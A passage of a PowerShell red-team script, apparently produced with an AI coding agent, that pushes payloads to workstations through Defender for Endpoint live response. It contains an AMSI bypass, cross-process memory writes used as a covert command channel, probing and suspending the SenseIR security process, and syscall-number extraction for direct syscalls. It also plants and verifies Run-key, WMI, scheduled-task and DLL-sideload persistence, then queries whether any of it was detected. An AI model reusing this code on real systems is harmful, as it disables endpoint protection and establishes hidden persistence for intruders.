    [byte[]]$newCmdBytes = [Text.Encoding]::ASCII.GetBytes($newCmd)
    $bw = 0
    [I15F2B]::WriteProcessMemory($hProc, [IntPtr]::Add([IntPtr]::new([long]$prev.address), 64), $newCmdBytes, $newCmdBytes.Length, [ref]$bw)
    [byte[]]$rb = New-Object byte[] $newCmdBytes.Length
    $br2 = 0
    [I15F2B]::ReadProcessMemory($hProc, [IntPtr]::Add([IntPtr]::new([long]$prev.address), 64), $rb, $rb.Length, [ref]$br2)
    $rbStr = [Text.Encoding]::ASCII.GetString($rb)
    Write-Output "C2_BIDIR_SESS2: wrote='$newCmd' read='$rbStr' match=$($newCmd -eq $rbStr)"
    Write-Output "*** BIDIRECTIONAL_MEMORY_C2_CROSS_SESSION ***"
}

[I15F2B]::CloseHandle($hProc)

# Update state
$prev.PSObject.Properties.Remove('timestamp')
$updated = @{
    marker = $prev.marker
    target = $prev.target
    pid = $prev.pid
    address = $prev.address
    session2_verified = $true
    session2_reexec = ($exitCode -eq 0xDEADBEEF)
    session2_timestamp = (Get-Date -Format 'yyyy-MM-ddTHH:mm:ss')
} | ConvertTo-Json
$updated | Set-Content $injectFile -Force
Write-Output "STATE_UPDATED"
'@
Run-B64 -testName 'S2_B_CROSS_SESSION' -machineId $ws2 -code $s2b -timeout 300
Start-Sleep 20

# S2_C: MsSense/SenseIR access and suspension attempt
$s2c = @'
$ErrorActionPreference = 'Continue'
try { $a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils'); $f=$a.GetField('amsiInitFailed','NonPublic,Static'); $f.SetValue($null,$true) } catch {}

Write-Output "=== MSSENSE_SENSEIR_ACCESS ==="

$n = [char]10
$code = 'using System;' + $n + 'using System.Runtime.InteropServices;' + $n + 'public class I15F2C {' + $n + '    [DllImport("kernel32.dll")] public static extern IntPtr OpenProcess(uint a, bool b, int c);' + $n + '    [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);' + $n + '    [DllImport("ntdll.dll")] public static extern int NtSuspendProcess(IntPtr h);' + $n + '    [DllImport("ntdll.dll")] public static extern int NtResumeProcess(IntPtr h);' + $n + '    [DllImport("kernel32.dll")] public static extern bool VirtualProtectEx(IntPtr h, IntPtr a, uint s, uint p, ref uint o);' + $n + '}'
Add-Type -TypeDefinition $code -Language CSharp

# MsSense access matrix
$msSense = Get-Process -Name MsSense -EA SilentlyContinue | Select-Object -First 1
$senseIR = Get-Process -Name SenseIR -EA SilentlyContinue | Select-Object -First 1

foreach ($proc in @(@{N='MsSense';P=$msSense},@{N='SenseIR';P=$senseIR})) {
    if (-not $proc.P) { Write-Output "$($proc.N): NOT_FOUND"; continue }
    Write-Output "`n--- $($proc.N) PID=$($proc.P.Id) ---"

    $accessRights = @{
        'QUERY_LIMITED'   = 0x1000
        'QUERY_INFO'      = 0x0400
        'VM_READ'         = 0x0010
        'VM_WRITE'        = 0x0020
        'VM_OPERATION'    = 0x0008
        'SUSPEND_RESUME'  = 0x0800
        'TERMINATE'       = 0x0001
        'DUP_HANDLE'      = 0x0040
        'ALL_ACCESS'      = 0x1F0FFF
    }

    foreach ($label in ($accessRights.Keys | Sort-Object)) {
        $rights = $accessRights[$label]
        $h = [I15F2C]::OpenProcess($rights, $false, $proc.P.Id)
        $result = if ($h -ne [IntPtr]::Zero) { 'GRANTED' } else { 'DENIED' }
        Write-Output "  $label (0x$($rights.ToString('X'))): $result handle=$h"
        if ($h -ne [IntPtr]::Zero) { [I15F2C]::CloseHandle($h) }
    }

    # Suspend/resume test for SenseIR only (MsSense is PPL)
    if ($proc.N -eq 'SenseIR') {
        $hSR = [I15F2C]::OpenProcess(0x0800, $false, $proc.P.Id)
        if ($hSR -ne [IntPtr]::Zero) {
            $suspResult = [I15F2C]::NtSuspendProcess($hSR)
            Write-Output "  SUSPEND: NTSTATUS=0x$($suspResult.ToString('X8'))"
            if ($suspResult -eq 0) {
                Write-Output "  *** SENSEIR SUSPENDED ***"
                Start-Sleep -Milliseconds 1000
                $resumeResult = [I15F2C]::NtResumeProcess($hSR)
                Write-Output "  RESUME: NTSTATUS=0x$($resumeResult.ToString('X8'))"
                Write-Output "  *** SENSEIR SUSPEND/RESUME CONFIRMED ***"
            }
            [I15F2C]::CloseHandle($hSR)
        }
    }
}

# SSN extraction for direct syscall capability
Write-Output "`n--- SSN EXTRACTION ---"
$ntdllBytes = [IO.File]::ReadAllBytes("$env:SystemRoot\System32\ntdll.dll")
Write-Output "NTDLL: $($ntdllBytes.Length) bytes"

$peOff = [BitConverter]::ToInt32($ntdllBytes, 0x3C)
$numSec = [BitConverter]::ToInt16($ntdllBytes, $peOff + 6)
$optSize = [BitConverter]::ToInt16($ntdllBytes, $peOff + 20)
$secStart = $peOff + 24 + $optSize
$textOff = 0; $textSize = 0
for ($i = 0; $i -lt $numSec; $i++) {
    $so = $secStart + ($i * 40)
    $sn = [Text.Encoding]::ASCII.GetString($ntdllBytes, $so, 8).Trim([char]0)
    if ($sn -eq '.text') { $textOff = [BitConverter]::ToInt32($ntdllBytes, $so + 20); $textSize = [BitConverter]::ToInt32($ntdllBytes, $so + 8) }
}

$ssnCount = 0; $ssns = @()
for ($i = $textOff; $i -lt ($textOff + $textSize - 8); $i++) {
    if ($ntdllBytes[$i] -eq 0x4C -and $ntdllBytes[$i+1] -eq 0x8B -and $ntdllBytes[$i+2] -eq 0xD1 -and $ntdllBytes[$i+3] -eq 0xB8) {
        $ssn = [BitConverter]::ToInt32($ntdllBytes, $i+4)
        if ($ssn -ge 0 -and $ssn -lt 0x200) {
            $ssnCount++
            if ($ssnCount -le 10) { $ssns += "0x$($ssn.ToString('X4')) @0x$($i.ToString('X'))" }
        }
    }
}
Write-Output "SSN_STUBS: $ssnCount total"
foreach ($s in $ssns) { Write-Output "  $s" }
Write-Output "DIRECT_SYSCALL_CAPABLE: $(if($ssnCount -gt 50){'YES'}else{'NO'})"
'@
Run-B64 -testName 'S2_C_MSSENSE_ACCESS' -machineId $ws2 -code $s2c -timeout 300
Start-Sleep 15

Write-Output "`n=== STREAM 2 COMPLETE ==="

# ============================================================
# STREAM 3 (ws3): CROSS-REBOOT PERSISTENCE + CONTEXT VERIFY
# Deploy persistence → store state → verify after potential reboot
# ============================================================
Write-Output "`n========================================"
Write-Output "=== STREAM 3: WS3 - PERSISTENCE ==="
Write-Output "========================================"

# S3_A: Deploy MsSense directory persistence + DLL sideload markers
$s3a = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== PERSISTENCE_DEPLOY ==="

$atpDirs = @(
    'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
    'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp'
    'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Cache'
    'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads'
)

# Check directory writeability
Write-Output "--- DIR_ACCESS ---"
foreach ($dir in $atpDirs) {
    if (-not (Test-Path $dir)) { Write-Output "$dir`: NOT_EXISTS"; continue }
    $testFile = "$dir\i15f_write_test.tmp"
    try {
        Set-Content $testFile -Value "WRITE_TEST $(Get-Date -f s)" -Force
        if (Test-Path $testFile) { Write-Output "$dir`: WRITABLE"; Remove-Item $testFile -Force }
        else { Write-Output "$dir`: WRITE_FAILED" }
    } catch { Write-Output "$dir`: ERR=$_" }
}

$outDir = $atpDirs[0]  # PSScriptOutputs

# Deploy 7 persistence mechanisms
Write-Output "`n--- DEPLOYING PERSISTENCE ---"
$canary = "I15F_$(Get-Date -Format 'yyyyMMddHHmmss')"

# P1: Registry Run key
try { Set-ItemProperty -Path 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run' -Name 'i15f_persist' -Value "echo $canary" -Force; Write-Output "P1_REGISTRY: SET=$canary" } catch { Write-Output "P1_REGISTRY: ERR=$_" }

# P2: MDE directory file
try { Set-Content "$outDir\i15f_persist.dat" -Value $canary -Force; Write-Output "P2_MDE_FILE: WRITTEN" } catch { Write-Output "P2_MDE_FILE: ERR=$_" }

# P3: WMI EventFilter
try { $filter = Set-WmiInstance -Class __EventFilter -Namespace 'root\subscription' -Arguments @{Name='i15f_filter';EventNameSpace='root\cimv2';QueryLanguage='WQL';Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'"} -ErrorAction Stop; Write-Output "P3_WMI: FILTER=$($filter.__PATH)" } catch { Write-Output "P3_WMI: ERR=$_" }

# P4: Scheduled Task
try { & schtasks /create /tn i15f_persist /tr "echo $canary" /sc daily /st 03:00 /f 2>&1 | Out-Null; Write-Output "P4_SCHTASK: CREATED" } catch { Write-Output "P4_SCHTASK: ERR=$_" }

# P5: Environment variable
try { [Environment]::SetEnvironmentVariable('I15F_PERSIST', $canary, 'Machine'); Write-Output "P5_ENV: SET" } catch { Write-Output "P5_ENV: ERR=$_" }

# P6: Event log entry
try { Write-EventLog -LogName Application -Source 'Application' -EventID 9876 -Message "I15F_CANARY=$canary" -EntryType Information; Write-Output "P6_EVENTLOG: WRITTEN" } catch { Write-Output "P6_EVENTLOG: ERR=$_" }

# P7: DLL markers in MsSense directory
$msSensePath = (Get-Process MsSense -EA SilentlyContinue | Select-Object -First 1).Path
$msSenseDir = if ($msSensePath) { Split-Path $msSensePath } else { 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection' }
Write-Output "`nMSSENSE_DIR: $msSenseDir"

# Check if MsSense dir is writable
$dllTestFile = "$msSenseDir\i15f_dll_test.tmp"
try {
    Set-Content $dllTestFile -Value "DLL_WRITE_TEST" -Force
    if (Test-Path $dllTestFile) {
        Write-Output "MSSENSE_DIR_WRITABLE: YES"
        Remove-Item $dllTestFile -Force

        # Place DLL marker (not actual DLL, just proof of write)
        $dllNames = @('version.dll','MpClient.dll','dbghelp.dll','wintrust.dll','crypt32.dll')
        foreach ($dll in $dllNames) {
            $marker = "$msSenseDir\i15f_$dll.marker"
            try {
                Set-Content $marker -Value "DLL_SIDELOAD_MARKER:$dll CANARY=$canary TIME=$(Get-Date -f s)" -Force
                Write-Output "  DLL_MARKER: $dll PLACED"
            } catch { Write-Output "  DLL_MARKER: $dll ERR=$_" }
        }
    } else { Write-Output "MSSENSE_DIR_WRITABLE: NO" }
} catch { Write-Output "MSSENSE_DIR_WRITABLE: ERR=$_" }

# Store boot time and deploy state
$bootTime = (Get-CimInstance Win32_OperatingSystem).LastBootUpTime.ToString('yyyy-MM-ddTHH:mm:ss')
$state = @{
    canary = $canary
    bootTime = $bootTime
    deployTime = (Get-Date -Format 'yyyy-MM-ddTHH:mm:ss')
    whoami = (whoami)
    hostname = (hostname)
    msSenseDir = $msSenseDir
    methods = @('registry','mde_file','wmi','schtask','env','eventlog','dll_markers')
} | ConvertTo-Json
$state | Set-Content "$outDir\i15f_persist_state.json" -Force
Write-Output "`nSTATE_SAVED: i15f_persist_state.json BOOT=$bootTime"
Write-Output "*** PERSISTENCE_DEPLOYED ***"
'@
Run-B64 -testName 'S3_A_DEPLOY' -machineId $ws3 -code $s3a -timeout 300
Start-Sleep 20

# S3_B: Verify persistence survived (in same session, to baseline)
$s3b = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== PERSISTENCE_VERIFY ==="

$outDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
$stateFile = "$outDir\i15f_persist_state.json"
if (-not (Test-Path $stateFile)) { Write-Output "NO_STATE"; return }

$state = [IO.File]::ReadAllText($stateFile) | ConvertFrom-Json
Write-Output "CANARY: $($state.canary)"
Write-Output "DEPLOY_TIME: $($state.deployTime)"
Write-Output "BOOT_AT_DEPLOY: $($state.bootTime)"

$currentBoot = (Get-CimInstance Win32_OperatingSystem).LastBootUpTime.ToString('yyyy-MM-ddTHH:mm:ss')
Write-Output "CURRENT_BOOT: $currentBoot"
Write-Output "REBOOTED_SINCE: $($state.bootTime -ne $currentBoot)"

$found = 0; $total = 7

# P1: Registry
try { $val = (Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run' -Name 'i15f_persist' -EA Stop).i15f_persist; Write-Output "P1_REGISTRY: FOUND=$val"; $found++ } catch { Write-Output "P1_REGISTRY: MISSING" }

# P2: MDE file
if (Test-Path "$outDir\i15f_persist.dat") { $data = Get-Content "$outDir\i15f_persist.dat"; Write-Output "P2_MDE_FILE: FOUND=$data"; $found++ } else { Write-Output "P2_MDE_FILE: MISSING" }

# P3: WMI
try { $f = Get-WmiObject -Namespace 'root\subscription' -Class __EventFilter -Filter "Name='i15f_filter'" -EA Stop; Write-Output "P3_WMI: FOUND=$($f.Name)"; $found++ } catch { Write-Output "P3_WMI: MISSING" }

# P4: Scheduled Task
try { $t = & schtasks /query /tn i15f_persist 2>&1; if ($t -match 'i15f_persist') { Write-Output "P4_SCHTASK: FOUND"; $found++ } else { Write-Output "P4_SCHTASK: MISSING" } } catch { Write-Output "P4_SCHTASK: MISSING" }

# P5: Env
$envVal = [Environment]::GetEnvironmentVariable('I15F_PERSIST', 'Machine')
if ($envVal) { Write-Output "P5_ENV: FOUND=$envVal"; $found++ } else { Write-Output "P5_ENV: MISSING" }

# P6: EventLog
try { $evt = Get-WinEvent -FilterHashtable @{LogName='Application';ID=9876} -MaxEvents 1 -EA Stop; if ($evt.Message -match 'I15F_CANARY') { Write-Output "P6_EVENTLOG: FOUND"; $found++ } else { Write-Output "P6_EVENTLOG: NOT_MATCH" } } catch { Write-Output "P6_EVENTLOG: MISSING" }

# P7: DLL markers
$msSenseDir = $state.msSenseDir
$dllNames = @('version.dll','MpClient.dll','dbghelp.dll','wintrust.dll','crypt32.dll')
$dllFound = 0
foreach ($dll in $dllNames) {
    $marker = "$msSenseDir\i15f_$dll.marker"
    if (Test-Path $marker) { $data = Get-Content $marker; Write-Output "  DLL_$dll`: FOUND"; $dllFound++ }
    else { Write-Output "  DLL_$dll`: MISSING" }
}
if ($dllFound -gt 0) { $found++; Write-Output "P7_DLL_MARKERS: $dllFound/$($dllNames.Count) persist" }
else { Write-Output "P7_DLL_MARKERS: NONE" }

Write-Output "`nPERSISTENCE_RESULT: $found/$total methods survived"
Write-Output "CONTEXT: user=$(whoami) parent=$((Get-Process -Id $PID).Parent.ProcessName) lang=$($ExecutionContext.SessionState.LanguageMode)"
Write-Output "*** PERSISTENCE_VERIFICATION_COMPLETE ***"
'@
Run-B64 -testName 'S3_B_VERIFY' -machineId $ws3 -code $s3b -timeout 180
Start-Sleep 20

# S3_C: Cleanup persistence artifacts
$s3c = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== PERSISTENCE_CLEANUP ==="
$removed = 0

# P1: Registry
try { Remove-ItemProperty -Path 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run' -Name 'i15f_persist' -Force -EA Stop; Write-Output "P1: REMOVED"; $removed++ } catch { Write-Output "P1: SKIP ($($_.Exception.Message))" }

# P2: MDE file
$outDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
try { Remove-Item "$outDir\i15f_persist.dat" -Force -EA Stop; Write-Output "P2: REMOVED"; $removed++ } catch { Write-Output "P2: SKIP" }

# P3: WMI
try { Get-WmiObject -Namespace 'root\subscription' -Class __EventFilter -Filter "Name='i15f_filter'" -EA Stop | Remove-WmiObject; Write-Output "P3: REMOVED"; $removed++ } catch { Write-Output "P3: SKIP" }

# P4: Scheduled Task
try { & schtasks /delete /tn i15f_persist /f 2>&1 | Out-Null; Write-Output "P4: REMOVED"; $removed++ } catch { Write-Output "P4: SKIP" }

# P5: Env
try { [Environment]::SetEnvironmentVariable('I15F_PERSIST', $null, 'Machine'); Write-Output "P5: REMOVED"; $removed++ } catch { Write-Output "P5: SKIP" }

# P6: EventLog (can't delete individual entries)
Write-Output "P6: SKIP (event log entries are immutable)"

# P7: DLL markers
$stateFile = "$outDir\i15f_persist_state.json"
if (Test-Path $stateFile) {
    $state = [IO.File]::ReadAllText($stateFile) | ConvertFrom-Json
    $dllNames = @('version.dll','MpClient.dll','dbghelp.dll','wintrust.dll','crypt32.dll')
    foreach ($dll in $dllNames) {
        $marker = "$($state.msSenseDir)\i15f_$dll.marker"
        if (Test-Path $marker) { Remove-Item $marker -Force -EA SilentlyContinue; Write-Output "  DLL_$dll`: REMOVED" }
    }
    $removed++
}

# Cleanup state files
Remove-Item "$outDir\i15f_persist_state.json" -Force -EA SilentlyContinue
Remove-Item "$outDir\i15f_inject.json" -Force -EA SilentlyContinue
Remove-Item "$outDir\i15f_perms.json" -Force -EA SilentlyContinue
Write-Output "`nSTATE_FILES: CLEANED"
Write-Output "CLEANUP: $removed/7 artifacts removed"
Write-Output "*** CLEANUP_COMPLETE ***"
'@
Run-B64 -testName 'S3_C_CLEANUP' -machineId $ws3 -code $s3c -timeout 180
Start-Sleep 15

Write-Output "`n=== STREAM 3 COMPLETE ==="

# ============================================================
# PHASE 4: AH OPSEC AUDIT (across all machines)
# ============================================================
Write-Output "`n========================================"
Write-Output "=== PHASE 4: AH OPSEC AUDIT ==="
Write-Output "========================================"

function Run-AH($name, $kql) {
    Ensure-Token
    Write-Output "[$name] Running..."
    try {
        $body = @{ Query = $kql } | ConvertTo-Json
        $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/advancedqueries/run" -Headers $script:headers -Method POST -Body $body -ContentType 'application/json'
        $rows = if ($resp.Results) { $resp.Results.Count } else { 0 }
        $output = "Rows=$rows`n"
        foreach ($row in ($resp.Results | Select-Object -First 20)) { $output += "  $($row | ConvertTo-Json -Compress)`n" }
        $results[$name] = @{S='OK';O=$output;T=(Get-Date -Format 'HH:mm:ss')}
        Write-Output "[$name] $rows rows"
    } catch {
        $results[$name] = @{S='FAIL';O=$_.Exception.Message;T=(Get-Date -Format 'HH:mm:ss')}
        Write-Output "[$name] FAIL"
    }
}

Run-AH -name 'AH_PROCESS_TREE' -kql 'DeviceProcessEvents | where Timestamp > ago(4h) | where InitiatingProcessFileName =~ "SenseIR.exe" | summarize count() by DeviceName, FileName | order by count_ desc | take 30'
Run-AH -name 'AH_INJECTION' -kql 'DeviceEvents | where Timestamp > ago(4h) | where ActionType in ("CreateRemoteThreadApiCall","NtAllocateVirtualMemoryApiCall","NtAllocateVirtualMemoryRemoteApiCall") | summarize count() by DeviceName, ActionType | order by count_ desc'
Run-AH -name 'AH_ALERTS' -kql 'DeviceAlertEvents | where Timestamp > ago(4h) | project Timestamp, DeviceName, Title, Category, Severity | order by Timestamp desc | take 30'
Run-AH -name 'AH_FILE_ACTIVITY' -kql 'DeviceFileEvents | where Timestamp > ago(4h) | where InitiatingProcessFileName in ("powershell.exe","cmd.exe") | where FolderPath !contains "PSScriptOutputs" | summarize count() by DeviceName, ActionType, FileName | order by count_ desc | take 20'
Run-AH -name 'AH_REGISTRY' -kql 'DeviceRegistryEvents | where Timestamp > ago(4h) | where InitiatingProcessFileName == "powershell.exe" | summarize count() by DeviceName, ActionType | order by count_ desc | take 20'
Run-AH -name 'AH_SIDELOAD' -kql 'DeviceImageLoadEvents | where Timestamp > ago(4h) | where FolderPath contains "Windows Defender Advanced Threat Protection" | where FileName in ("version.dll","MpClient.dll","dbghelp.dll","wintrust.dll","crypt32.dll") | project Timestamp, DeviceName, FileName, FolderPath, SHA256 | take 20'

# ============================================================
# RESULTS SUMMARY
# ============================================================
Write-Output "`n`n========================================"
Write-Output "=== ITER15F RESULTS SUMMARY ==="
Write-Output "========================================"

$pass = 0; $fail = 0; $total = 0
foreach ($key in ($results.Keys | Sort-Object)) {
    $total++
    $r = $results[$key]
    if ($r.S -in @('Succeeded','OK')) { $pass++ } else { $fail++ }
}
Write-Output "TOTAL: $total PASS: $pass FAIL: $fail"
Write-Output "RATE: $(if($total -gt 0){[math]::Round($pass/$total*100)}else{0})%"

foreach ($key in ($results.Keys | Sort-Object)) {
    $r = $results[$key]
    Write-Output "`n--- $key ---"
    Write-Output "Status: $($r.S) Time: $($r.T)"
    Write-Output "Output:"
    Write-Output $r.O
}

# Save results
$sb = [System.Text.StringBuilder]::new()
[void]$sb.AppendLine("=== ITER15F PARALLEL MEGA RESULTS ===")
[void]$sb.AppendLine("TOTAL=$total PASS=$pass FAIL=$fail RATE=$(if($total -gt 0){[math]::Round($pass/$total*100)}else{0})%")
[void]$sb.AppendLine("TIMESTAMP=$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')")
[void]$sb.AppendLine("")
foreach ($key in ($results.Keys | Sort-Object)) {
    $r = $results[$key]
    [void]$sb.AppendLine("--- $key ---")
    [void]$sb.AppendLine("Status: $($r.S)")
    [void]$sb.AppendLine("Time: $($r.T)")
    [void]$sb.AppendLine("Output:")
    [void]$sb.AppendLine($r.O)
    [void]$sb.AppendLine("")
}
$resultsFile = "C:\Users\akefa\.claude\plans\iter15f_results.txt"
try { [IO.File]::WriteAllText($resultsFile, $sb.ToString()) } catch { $sb.ToString() | Out-File $resultsFile -Force }
Write-Output "`nResults saved: $resultsFile"
Write-Output "END: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"
